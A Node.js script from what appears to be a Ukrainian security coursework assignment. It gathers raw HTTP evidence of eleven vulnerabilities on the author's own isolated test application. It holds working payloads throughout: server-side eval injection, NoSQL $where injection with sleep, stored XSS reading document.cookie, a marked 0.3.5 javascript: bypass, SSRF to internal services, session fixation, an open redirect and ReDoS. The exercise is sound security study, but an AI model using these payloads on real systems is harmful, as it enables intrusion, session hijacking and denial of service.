// Збирання доказів експлуатованості (етап 3 РГР) на ВЛАСНОМУ ізольованому стенді.
// Для кожної вразливості зберігає сирий HTTP-запит і фрагмент відповіді у evidence/V-xx.txt.
// Запуск (стенд має працювати):  node evidence/collect.mjs ../evidence/raw
// Адреси беруться зі змінних TARGET_URL, MONGODB_URI, INTERNAL_URL (див. security/lib.mjs);
// у docker compose внутрішні цілі SSRF — http://internal-api:8081/ та http://mongo:27017/.
import fs from "node:fs";
import path from "node:path";
import { BASE, INTERNAL_URL, MONGODB_URI, USERS, Client, loggedIn, withDb, uniqueName } from "../security/lib.mjs";

const OUT = process.argv[2] || "evidence-out";
fs.mkdirSync(OUT, { recursive: true });
const MONGO_HTTP = process.env.MONGO_HTTP_URL || `http://${new URL(MONGODB_URI.replace("mongodb://", "http://")).host}/`;
const host = new URL(BASE).host;

const shortCookie = (c) => c.cookieHeader().replace(/(=s%3A[^.;]{6})[^;]*/g, "$1…");

function reqText(method, p, c, form) {
    const lines = [`${method} ${p} HTTP/1.1`, `Host: ${host}`];
    const ck = c && c.cookieHeader();
    if (ck) lines.push(`Cookie: ${shortCookie(c)}`);
    if (form) {
        lines.push("Content-Type: application/x-www-form-urlencoded", "", new URLSearchParams(form).toString());
    }
    return lines.join("\n");
}

function resText(r, { headers = [], excerpt = null, maxBody = 600 } = {}) {
    const lines = [`HTTP/1.1 ${r.status}`];
    for (const h of headers) {
        const v = h === "set-cookie" ? r.setCookies.join(" | ") : r.headers.get(h);
        if (v) lines.push(`${h}: ${v.replace(/(=s%3A[^.;]{6})[^;]*/g, "$1…")}`);
    }
    lines.push("");
    if (excerpt) {
        const found = [...r.body.matchAll(excerpt)].map(m => m[0].replace(/\s+/g, " ").trim());
        lines.push(found.length ? found.join("\n") : "(фрагмент не знайдено)");
    } else {
        lines.push(r.body.slice(0, maxBody));
    }
    return lines.join("\n");
}

const records = {};
function save(id, title, parts) {
    const txt = [`${id}. ${title}`, `Ціль: ${BASE} (власний ізольований стенд)`, `Час: ${new Date().toISOString()}`, "", ...parts].join("\n");
    fs.writeFileSync(path.join(OUT, `${id}.txt`), txt + "\n");
    records[id] = txt;
    console.log(`--- ${id} ---\n${txt}\n`);
}

// V-01: виконання JavaScript через eval()
{
    const c = await loggedIn(USERS.user1);
    const payload = "(function(){res.setHeader('X-Proof','node '+process.version+' pid='+process.pid+' files='+require('fs').readdirSync('.').slice(0,6).join(','));return 1})()";
    const form = { preTax: payload, afterTax: "1", roth: "1" };
    const r = await c.post("/contributions", form);
    save("V-01", "Ін'єкція серверного JavaScript (eval) у POST /contributions", [
        "Запит:", reqText("POST", "/contributions", c, form), "",
        "Відповідь:", resText(r, { headers: ["x-proof", "content-type"], excerpt: /Contributions updated successfully\./g })]);
}

// V-02: NoSQL-ін'єкція в $where
{
    const c = await loggedIn(USERS.user1);
    const p1 = `/allocations/${USERS.user1.id}?threshold=${encodeURIComponent("1'; return 1 == '1")}`;
    const r1 = await c.get(p1);
    const p2 = `/allocations/${USERS.user1.id}?threshold=${encodeURIComponent("0'; sleep(400); return '1")}`;
    const t0 = Date.now(); await c.get(p2); const ms = Date.now() - t0;
    const n = await withDb(db => db.collection("allocations").countDocuments());
    save("V-02", "NoSQL-ін'єкція в оператор $where (GET /allocations)", [
        "Запит 1 (обхід фільтра):", reqText("GET", p1, c), "",
        "Відповідь 1:", resText(r1, { excerpt: /Asset Allocations for [^<]+/g }), "",
        "Запит 2 (виконання sleep() у MongoDB):", reqText("GET", p2, c), "",
        `Відповідь 2: отримана через ${ms} мс; документів у колекції allocations: ${n} (≈ ${n} × 400 мс)`]);
}

// V-03: IDOR
{
    const c = await loggedIn(USERS.user1);
    const p = `/allocations/${USERS.user2.id}`;
    const r = await c.get(p);
    save("V-03", "IDOR: перегляд чужого розподілу активів (GET /allocations/:userId)", [
        `Сесія належить user1 (id=${USERS.user1.id}); у URL — id=${USERS.user2.id} (user2).`, "",
        "Запит:", reqText("GET", p, c), "",
        "Відповідь:", resText(r, { excerpt: /Asset Allocations for [^<]+|Domestic Stocks :\s*<strong>[^<]+/g })]);
}

// V-04: доступ звичайного користувача до функцій адміністратора
{
    const before = await withDb(db => db.collection("users").findOne({ _id: USERS.user2.id }));
    const c = await loggedIn(USERS.user1);
    const r1 = await c.get("/benefits");
    const form = { userId: String(USERS.user2.id), benefitStartDate: "2099-12-31" };
    const r2 = await c.request("POST", "/benefits", { form });
    const after = await withDb(db => db.collection("users").findOne({ _id: USERS.user2.id }));
    save("V-04", "Відсутній контроль доступу до /benefits (функція адміністратора)", [
        "Сесія належить звичайному працівнику user1 (isAdmin відсутній).", "",
        "Запит 1:", reqText("GET", "/benefits", c), "",
        "Відповідь 1:", resText(r1, { excerpt: /<h3 class="panel-title">[^<]+|<td>(John|Will)<\/td>/g }), "",
        "Запит 2:", reqText("POST", "/benefits", c, form), "",
        "Відповідь 2:", resText(r2, { excerpt: /Benefits updated successfully[^<]*/g }), "",
        `БД users._id=${USERS.user2.id}: benefitStartDate до = ${before.benefitStartDate}, після = ${after.benefitStartDate}`]);
    await withDb(db => db.collection("users").updateOne({ _id: USERS.user2.id }, { $set: { benefitStartDate: before.benefitStartDate } }));
}

// V-05: збережений XSS у профілі (спрацьовує в адміністратора на /benefits)
{
    const c = new Client();
    const name = uniqueName("xss");
    await c.signup(name);
    const payload = "<script>document.write('XSS:'+document.cookie)</script>";
    const form = { firstName: payload, lastName: "Victim", bankRouting: "123456#" };
    const r = await c.post("/profile", form);
    const admin = await loggedIn(USERS.admin);
    const ben = await admin.get("/benefits");
    fs.writeFileSync(path.join(OUT, "V-05.username"), name);
    save("V-05", "Збережений XSS через поле firstName (POST /profile → GET /benefits адміністратора)", [
        "Запит (працівник-зловмисник):", reqText("POST", "/profile", c, form), "",
        "Відповідь:", resText(r, { excerpt: /Profile updated successfully[^<]*/g }), "",
        "Запит (адміністратор відкриває список працівників):", reqText("GET", "/benefits", admin), "",
        "Відповідь — сценарій вставлено в сторінку без екранування:", resText(ben, { excerpt: /<td><script>[^\n]*<\/script><\/td>/g, headers: ["set-cookie"] }),
        "", "Cookie сесії не має HttpOnly, тому document.cookie повертає ідентифікатор сесії адміністратора (див. знімок екрана)."]);
}

// V-06: XSS у нотатках через marked 0.3.5
{
    const c = await loggedIn(USERS.user1);
    const memo = "[Звіт за квартал](javascript&#58this;alert(document.cookie&#41;)";
    const r = await c.post("/memos", { memo });
    save("V-06", "Збережений XSS у нотатках через вразливу бібліотеку marked 0.3.5 (POST /memos)", [
        "Запит:", reqText("POST", "/memos", c, { memo }), "",
        "Відповідь — посилання зі схемою javascript: пройшло sanitize:", resText(r, { excerpt: /<a href="javascript[^"]*">[^<]*<\/a>/g }), "",
        "Браузер декодує &#58 як «:», тому клік виконує alert(document.cookie) у кожного, хто відкрив /memos."]);
}

// V-07: SSRF
{
    const c = await loggedIn(USERS.user1);
    const p1 = `/research?symbol=x&url=${encodeURIComponent(INTERNAL_URL)}`;
    const r1 = await c.get(p1);
    const p2 = `/research?symbol=&url=${encodeURIComponent(MONGO_HTTP)}`;
    const r2 = await c.get(p2);
    save("V-07", "SSRF: запит сервера до внутрішніх служб (GET /research)", [
        "Запит 1 (внутрішня служба internal-api, недоступна ззовні):", reqText("GET", p1, c), "",
        "Відповідь 1:", resText(r1, { maxBody: 400 }), "",
        "Запит 2 (порт MongoDB):", reqText("GET", p2, c), "",
        "Відповідь 2:", resText(r2, { maxBody: 300 })]);
}

// V-08: фіксація сесії
{
    const victim = new Client();
    const r0 = await victim.get("/login");
    const fixed = new Map(victim.cookies);
    const r1 = await victim.login(USERS.user1);
    const attacker = new Client(); attacker.cookies = new Map(fixed);
    const r2 = await attacker.get("/dashboard");
    save("V-08", "Фіксація сесії та cookie без HttpOnly/SameSite", [
        "Крок 1. Зловмисник отримує ідентифікатор сесії до входу:", reqText("GET", "/login", null), "",
        resText(r0, { headers: ["set-cookie"], excerpt: /<title>[^<]*<\/title>/g }), "",
        "Крок 2. Жертва входить із нав'язаним ідентифікатором:", reqText("POST", "/login", attacker, { userName: "user1", password: "User1_123" }), "",
        resText(r1, { headers: ["location", "set-cookie"], maxBody: 0 }) + "(нового Set-Cookie немає — ідентифікатор не змінився)", "",
        "Крок 3. Зловмисник з тим самим cookie відкриває кабінет жертви:", reqText("GET", "/dashboard", attacker), "",
        resText(r2, { excerpt: /<i class="fa fa-user"><\/i> [A-Za-z]+ [A-Za-z]+/g })]);
}

// V-09: паролі відкритим текстом і перелічування логінів
{
    const a = await new Client().login({ userName: "nosuchuser", password: "x" });
    const b = await new Client().login({ userName: "user1", password: "wrong" });
    const name = uniqueName("pw");
    await new Client().signup(name, "Rgr_Test_2026x");
    const docs = await withDb(db => db.collection("users").find({ $or: [{ _id: { $in: [1, 2, 3] } }, { userName: name }] },
        { projection: { userName: 1, password: 1 } }).toArray());
    save("V-09", "Паролі у відкритому вигляді та перелічування облікових записів", [
        "Запит 1:", reqText("POST", "/login", null, { userName: "nosuchuser", password: "x" }), "",
        resText(a, { excerpt: /Invalid (username|password)[^<]*/g }), "",
        "Запит 2:", reqText("POST", "/login", null, { userName: "user1", password: "wrong" }), "",
        resText(b, { excerpt: /Invalid (username|password)[^<]*/g }), "",
        "Вміст колекції users (db.users.find({}, {userName:1, password:1})):",
        ...docs.map(d => `  { _id: ${d._id}, userName: "${d.userName}", password: "${d.password}" }`)]);
}

// V-10: відкрите перенаправлення
{
    const c = await loggedIn(USERS.user1);
    const p = `/learn?url=${encodeURIComponent("https://evil.example/login")}`;
    const r = await c.get(p);
    save("V-10", "Відкрите перенаправлення (GET /learn)", [
        "Запит:", reqText("GET", p, c), "", "Відповідь:", resText(r, { headers: ["location"], maxBody: 120 })]);
}

// V-11: ReDoS
{
    const c = new Client();
    await c.signup(uniqueName("rd"));
    const rows = [];
    for (const n of [20, 23, 25, 27]) {
        const t0 = Date.now();
        await c.post("/profile", { firstName: "Test", bankRouting: "1".repeat(n) + "x" });
        rows.push(`  bankRouting = "1"×${n} + "x": ${Date.now() - t0} мс`);
    }
    // Паралельний «невинний» запит чекає, поки цикл подій зайнятий регулярним виразом.
    const slow = c.post("/profile", { firstName: "Test", bankRouting: "1".repeat(28) + "x" });
    await new Promise(r => setTimeout(r, 150));
    const t1 = Date.now(); await new Client().get("/login"); const blocked = Date.now() - t1;
    await slow;
    save("V-11", "ReDoS у перевірці bankRouting (POST /profile)", [
        "Запит:", reqText("POST", "/profile", c, { firstName: "Test", bankRouting: "1".repeat(27) + "x" }), "",
        "Час обробки залежно від довжини рядка (кожні +2 символи ≈ ×4):", ...rows, "",
        `Паралельний GET /login іншого користувача під час обробки рядка з 28 цифр: ${blocked} мс (звичайно < 20 мс).`]);
}

fs.writeFileSync(path.join(OUT, "index.json"), JSON.stringify(Object.keys(records)));
